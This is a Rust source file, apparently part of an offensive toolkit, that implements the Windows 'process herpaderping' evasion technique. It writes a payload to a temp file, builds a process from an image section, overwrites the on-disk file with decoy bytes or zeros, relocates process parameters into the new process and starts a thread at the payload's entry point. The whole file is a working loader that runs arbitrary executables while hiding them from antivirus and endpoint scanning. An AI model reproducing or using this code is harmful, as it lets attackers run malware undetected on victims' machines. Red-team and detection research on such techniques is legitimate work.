#![allow(non_snake_case)]

use std::io::Write;
use std::ptr::null_mut;

use ntapi::ntmmapi::{
    NtAllocateVirtualMemory, NtCreateSection, NtReadVirtualMemory, NtWriteVirtualMemory,
};
use ntapi::ntpebteb::PEB;
use ntapi::ntpsapi::{
    NtCreateProcessEx, NtCreateThreadEx, NtCurrentProcess, NtQueryInformationProcess,
    ProcessBasicInformation, PROCESS_BASIC_INFORMATION,
};
use ntapi::ntrtl::{
    RtlCreateProcessParametersEx, RtlDestroyProcessParameters, RtlInitUnicodeString,
    PRTL_USER_PROCESS_PARAMETERS, RTL_USER_PROC_PARAMS_NORMALIZED,
};

use winapi::ctypes::c_void;
use winapi::shared::ntdef::{NT_SUCCESS, UNICODE_STRING};
use winapi::um::errhandlingapi::GetLastError;
use winapi::um::fileapi::{
    CreateFileW, FlushFileBuffers, GetTempFileNameW, SetEndOfFile, SetFilePointerEx, WriteFile,
    OPEN_EXISTING,
};
use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
use winapi::um::processthreadsapi::GetProcessId;
use winapi::um::userenv::CreateEnvironmentBlock;
use winapi::um::winnt::{
    FILE_ATTRIBUTE_NORMAL, FILE_SHARE_DELETE, FILE_SHARE_READ, FILE_SHARE_WRITE, GENERIC_READ,
    GENERIC_WRITE, IMAGE_DOS_HEADER, IMAGE_NT_HEADERS64, IMAGE_NT_SIGNATURE, LARGE_INTEGER,
    MEM_COMMIT, MEM_RESERVE, PAGE_READONLY, PAGE_READWRITE, PROCESS_ALL_ACCESS, SECTION_ALL_ACCESS,
    SEC_IMAGE, THREAD_ALL_ACCESS,
};

use widestring::U16CString;

use crate::logger::{log_debug, log_ghost, log_info, log_ok, log_step, log_warn};

const PS_INHERIT_HANDLES: u32 = 4;
const MAX_NT_OFFSET: usize = 1024;
const FILE_BEGIN: u32 = 0;

const PARAM_POINTER_OFFSETS: [usize; 9] = [
    0x40, 0x58, 0x68, 0x78, 0x80, 0xB8, 0xC8, 0xD8, 0xE8,
];

pub fn run_herpaderp(target_path: &str, payload_path: &str) -> Result<(), String> {
    let buffer = std::fs::read(payload_path)
        .map_err(|e| format!("Failed to read payload '{}': {}", payload_path, e))?;
    if buffer.is_empty() {
        return Err("Payload is empty".to_string());
    }
    log_debug(&format!("Payload read: {} bytes", buffer.len()));

    let temp_dir = std::env::temp_dir();
    let dir_temp = U16CString::from_str(
        temp_dir
            .to_str()
            .ok_or_else(|| "Invalid temp dir path".to_string())?,
    )
    .map_err(|e| e.to_string())?;
    let prefix = U16CString::from_str("SP").map_err(|e| e.to_string())?;
    let mut temp_file_name: Vec<u16> = vec![0; 260];

    unsafe {
        let success = GetTempFileNameW(
            dir_temp.as_ptr(),
            prefix.as_ptr(),
            0,
            temp_file_name.as_mut_ptr(),
        );
        if success == 0 {
            return Err(format!("GetTempFileNameW failed: {}", GetLastError()));
        }
    }

    let file_path = String::from_utf16(&temp_file_name)
        .map_err(|e| e.to_string())?
        .trim_matches('\0')
        .to_string();

    log_ghost(&format!("Temp path: {}", file_path));

    create_file_section(
        file_path,
        buffer,
        dir_temp.to_string_lossy().to_string(),
        target_path,
    )
}

fn create_file_section(
    path_temp: String,
    buffer: Vec<u8>,
    dir_temp: String,
    decoy_path: &str,
) -> Result<(), String> {
    let payload_len = buffer.len();

    unsafe {
        log_step(1, "Writing payload to temp file");
        let mut destination = std::fs::OpenOptions::new()
            .write(true)
            .truncate(true)
            .open(&path_temp)
            .map_err(|e| format!("Open temp file failed: {}", e))?;

        destination
            .write_all(&buffer)
            .map_err(|e| format!("Write payload failed: {}", e))?;
        destination
            .flush()
            .map_err(|e| format!("Flush payload failed: {}", e))?;
        drop(destination);

        let path_name = U16CString::from_str(&path_temp).map_err(|e| e.to_string())?;

        let h_file = CreateFileW(
            path_name.as_ptr(),
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            null_mut(),
            OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL,
            null_mut(),
        );

        if h_file == INVALID_HANDLE_VALUE {
            return Err(format!("CreateFileW failed: {}", GetLastError()));
        }

        log_step(2, "Creating section from file");
        let mut h_section: *mut c_void = null_mut();
        let status = NtCreateSection(
            &mut h_section,
            SECTION_ALL_ACCESS,
            null_mut(),
            null_mut(),
            PAGE_READONLY,
            SEC_IMAGE,
            h_file,
        );

        if !NT_SUCCESS(status) {
            CloseHandle(h_file);
            return Err(format!("NtCreateSection failed: {:#X}", status));
        }

        log_step(3, "Creating process from section");
        let mut h_process: *mut c_void = null_mut();
        let status = NtCreateProcessEx(
            &mut h_process,
            PROCESS_ALL_ACCESS,
            null_mut(),
            NtCurrentProcess,
            PS_INHERIT_HANDLES,
            h_section,
            null_mut(),
            null_mut(),
            0,
        );

        CloseHandle(h_section);

        if !NT_SUCCESS(status) {
            CloseHandle(h_file);
            return Err(format!("NtCreateProcessEx failed: {:#X}", status));
        }

        let pid = GetProcessId(h_process);
        log_ok(&format!("Process created. PID: {}", pid));

        log_step(4, "Overwriting file on disk (herpaderp)");
        if let Err(e) = process_herpaderping(h_file, decoy_path, payload_len) {
            CloseHandle(h_file);
            CloseHandle(h_process);
            return Err(e);
        }

        CloseHandle(h_file);

        log_step(5, "Initializing process parameters");
        let image_base = match init_params(h_process, path_temp.clone(), dir_temp) {
            Ok(base) => base,
            Err(e) => {
                CloseHandle(h_process);
                return Err(e);
            }
        };

        let entry_rva = match search_entrypoint(&buffer) {
            Ok(rva) => rva,
            Err(e) => {
                CloseHandle(h_process);
                return Err(e);
            }
        };

        let entry_point = (image_base as usize + entry_rva) as *mut c_void;
        log_ghost(&format!(
            "Image base: {:#X}, entry RVA: {:#X}, OEP: {:#X}",
            image_base as usize, entry_rva, entry_point as usize
        ));

        log_step(6, "Creating thread at OEP");
        let mut h_thread: *mut c_void = null_mut();
        let status = NtCreateThreadEx(
            &mut h_thread,
            THREAD_ALL_ACCESS,
            null_mut(),
            h_process,
            entry_point,
            null_mut(),
            0,
            0,
            0,
            0,
            null_mut(),
        );

        if !NT_SUCCESS(status) {
            CloseHandle(h_process);
            return Err(format!("NtCreateThreadEx failed: {:#X}", status));
        }

        log_ok("Payload executed via herpaderping");

        CloseHandle(h_thread);
        CloseHandle(h_process);
    }

    Ok(())
}

fn process_herpaderping(
    h_file: *mut c_void,
    decoy_path: &str,
    payload_len: usize,
) -> Result<(), String> {
    let replacement = match std::fs::read(decoy_path) {
        Ok(bytes) if !bytes.is_empty() => {
            log_debug(&format!("Decoy content loaded: {} bytes", bytes.len()));
            bytes
        }
        _ => {
            log_warn(&format!(
                "Decoy '{}' unreadable; overwriting with zeros",
                decoy_path
            ));
            vec![0u8; payload_len]
        }
    };

    let distance: LARGE_INTEGER = unsafe { std::mem::zeroed() };

    if unsafe { SetFilePointerEx(h_file, distance, null_mut(), FILE_BEGIN) } == 0 {
        return Err(format!(
            "SetFilePointerEx failed: {}",
            unsafe { GetLastError() }
        ));
    }

    let mut bytes_written: u32 = 0;
    let ok = unsafe {
        WriteFile(
            h_file,
            replacement.as_ptr() as *const c_void,
            replacement.len() as u32,
            &mut bytes_written,
            null_mut(),
        )
    };

    if ok == 0 {
        return Err(format!("WriteFile failed: {}", unsafe { GetLastError() }));
    }

    unsafe {
        if FlushFileBuffers(h_file) == 0 {
            return Err(format!("FlushFileBuffers failed: {}", GetLastError()));
        }
        if SetEndOfFile(h_file) == 0 {
            return Err(format!("SetEndOfFile failed: {}", GetLastError()));
        }
    }

    log_ok(&format!(
        "On-disk image replaced with {} bytes ({} payload bytes)",
        bytes_written, payload_len
    ));
    Ok(())
}

fn patch_block_pointer(
    block: &mut [u8],
    offset: usize,
    local_base: usize,
    total: usize,
    delta: isize,
) {
    if offset + std::mem::size_of::<usize>() > block.len() {
        return;
    }
    let slot = unsafe { block.as_mut_ptr().add(offset) as *mut usize };
    let value = unsafe { std::ptr::read_unaligned(slot) };
    if value == 0 {
        return;
    }
    if value < local_base || value >= local_base + total {
        return;
    }
    let shifted = (value as isize).wrapping_add(delta) as usize;
    unsafe {
        std::ptr::write_unaligned(slot, shifted);
    }
}

fn init_params(
    h_process: *mut c_void,
    path_temp: String,
    dir_temp: String,
) -> Result<*mut c_void, String> {
    let command_line = path_temp.clone();
    let current_directory = dir_temp;
    let image_path = path_temp;

    let mut user_proc_params: PRTL_USER_PROCESS_PARAMETERS = unsafe { std::mem::zeroed() };
    let mut process_basic_information: PROCESS_BASIC_INFORMATION = unsafe { std::mem::zeroed() };
    let mut peb: PEB = unsafe { std::mem::zeroed() };

    let mut environment = null_mut();
    unsafe {
        if CreateEnvironmentBlock(&mut environment, null_mut(), 1) == 0 {
            return Err(format!("CreateEnvironmentBlock failed: {}", GetLastError()));
        }
    }

    let mut u_command_line: UNICODE_STRING = unsafe { std::mem::zeroed() };
    let mut u_current_directory: UNICODE_STRING = unsafe { std::mem::zeroed() };
    let mut u_image_path: UNICODE_STRING = unsafe { std::mem::zeroed() };

    let wide_command: Vec<u16> = command_line.encode_utf16().chain(Some(0)).collect();
    let wide_dir: Vec<u16> = current_directory.encode_utf16().chain(Some(0)).collect();
    let wide_image: Vec<u16> = image_path.encode_utf16().chain(Some(0)).collect();

    unsafe {
        RtlInitUnicodeString(&mut u_command_line, wide_command.as_ptr());
        RtlInitUnicodeString(&mut u_current_directory, wide_dir.as_ptr());
        RtlInitUnicodeString(&mut u_image_path, wide_image.as_ptr());
    }

    let mut status = unsafe {
        RtlCreateProcessParametersEx(
            &mut user_proc_params,
            &mut u_image_path,
            null_mut(),
            &mut u_current_directory,
            &mut u_command_line,
            environment,
            null_mut(),
            null_mut(),
            null_mut(),
            null_mut(),
            RTL_USER_PROC_PARAMS_NORMALIZED,
        )
    };

    if !NT_SUCCESS(status) {
        return Err(format!(
            "RtlCreateProcessParametersEx failed: {:#X}",
            status
        ));
    }

    status = unsafe {
        NtQueryInformationProcess(
            h_process,
            ProcessBasicInformation,
            &mut process_basic_information as *mut _ as *mut c_void,
            std::mem::size_of::<PROCESS_BASIC_INFORMATION>() as u32,
            null_mut(),
        )
    };

    if !NT_SUCCESS(status) {
        unsafe {
            let _ = RtlDestroyProcessParameters(user_proc_params);
        }
        return Err(format!("NtQueryInformationProcess failed: {:#X}", status));
    }

    status = unsafe {
        NtReadVirtualMemory(
            h_process,
            process_basic_information.PebBaseAddress as *mut c_void,
            &mut peb as *mut _ as *mut c_void,
            std::mem::size_of::<PEB>(),
            null_mut(),
        )
    };

    if !NT_SUCCESS(status) {
        unsafe {
            let _ = RtlDestroyProcessParameters(user_proc_params);
        }
        return Err(format!("NtReadVirtualMemory failed: {:#X}", status));
    }

    log_debug(&format!(
        "PEB: {:?}, ImageBase: {:?}",
        process_basic_information.PebBaseAddress, peb.ImageBaseAddress
    ));

    let local_base = user_proc_params as usize;
    let mut total = unsafe { (*user_proc_params).Length as usize };

    unsafe {
        if !(*user_proc_params).Environment.is_null() {
            let env_end = (*user_proc_params).Environment as usize
                + (*user_proc_params).EnvironmentSize as usize;
            if env_end > local_base + total {
                total = env_end - local_base;
            }
        }
    }

    if total == 0 {
        unsafe {
            let _ = RtlDestroyProcessParameters(user_proc_params);
        }
        return Err("Process parameters block is empty".to_string());
    }

    let mut block = unsafe { std::slice::from_raw_parts(local_base as *const u8, total).to_vec() };

    let mut remote_base: *mut c_void = local_base as *mut c_void;
    let mut remote_size = total;

    status = unsafe {
        NtAllocateVirtualMemory(
            h_process,
            &mut remote_base,
            0,
            &mut remote_size,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        )
    };

    if !NT_SUCCESS(status) {
        unsafe {
            let _ = RtlDestroyProcessParameters(user_proc_params);
        }
        return Err(format!("NtAllocateVirtualMemory failed: {:#X}", status));
    }

    let delta = remote_base as isize - local_base as isize;
    if delta != 0 {
        log_warn(&format!(
            "Remote allocation relocated by {:#X}; relocating internal pointers",
            delta
        ));
        for offset in PARAM_POINTER_OFFSETS {
            patch_block_pointer(&mut block, offset, local_base, total, delta);
        }
    }

    let mut written = 0usize;

    status = unsafe {
        NtWriteVirtualMemory(
            h_process,
            remote_base,
            block.as_ptr() as *mut c_void,
            block.len(),
            &mut written,
        )
    };

    if !NT_SUCCESS(status) {
        unsafe {
            let _ = RtlDestroyProcessParameters(user_proc_params);
        }
        return Err(format!("NtWriteVirtualMemory[1] failed: {:#X}", status));
    }

    let peb_base = process_basic_information.PebBaseAddress as *mut u8;
    let params_field_offset =
        unsafe { (&peb.ProcessParameters as *const _ as usize) - (&peb as *const _ as usize) };
    let remote_params_slot = unsafe { peb_base.add(params_field_offset) as *mut c_void };
    let mut remote_params_value = remote_base;

    status = unsafe {
        NtWriteVirtualMemory(
            h_process,
            remote_params_slot,
            &mut remote_params_value as *mut _ as *mut c_void,
            std::mem::size_of::<*mut c_void>(),
            &mut written,
        )
    };

    unsafe {
        let _ = RtlDestroyProcessParameters(user_proc_params);
    }

    if !NT_SUCCESS(status) {
        return Err(format!("NtWriteVirtualMemory[2] failed: {:#X}", status));
    }

    log_info(&format!(
        "ProcessParameters relocated to {:#X}",
        remote_base as usize
    ));

    Ok(peb.ImageBaseAddress)
}

fn search_entrypoint(buffer: &[u8]) -> Result<usize, String> {
    if buffer.len() < std::mem::size_of::<IMAGE_DOS_HEADER>() {
        return Err("Buffer too small for DOS header".to_string());
    }
    unsafe {
        let dos_header = buffer.as_ptr() as *const IMAGE_DOS_HEADER;
        if (*dos_header).e_magic != 0x5A4D {
            return Err("Invalid DOS signature".to_string());
        }
        let nt_offset = (*dos_header).e_lfanew as usize;
        if nt_offset > MAX_NT_OFFSET {
            return Err("NT header offset out of range".to_string());
        }
        if buffer.len() < nt_offset + std::mem::size_of::<IMAGE_NT_HEADERS64>() {
            return Err("Buffer too small for NT headers".to_string());
        }
        let nt_header = buffer.as_ptr().add(nt_offset) as *const IMAGE_NT_HEADERS64;
        if (*nt_header).Signature != IMAGE_NT_SIGNATURE {
            return Err("Invalid NT signature".to_string());
        }
        Ok((*nt_header).OptionalHeader.AddressOfEntryPoint as usize)
    }
}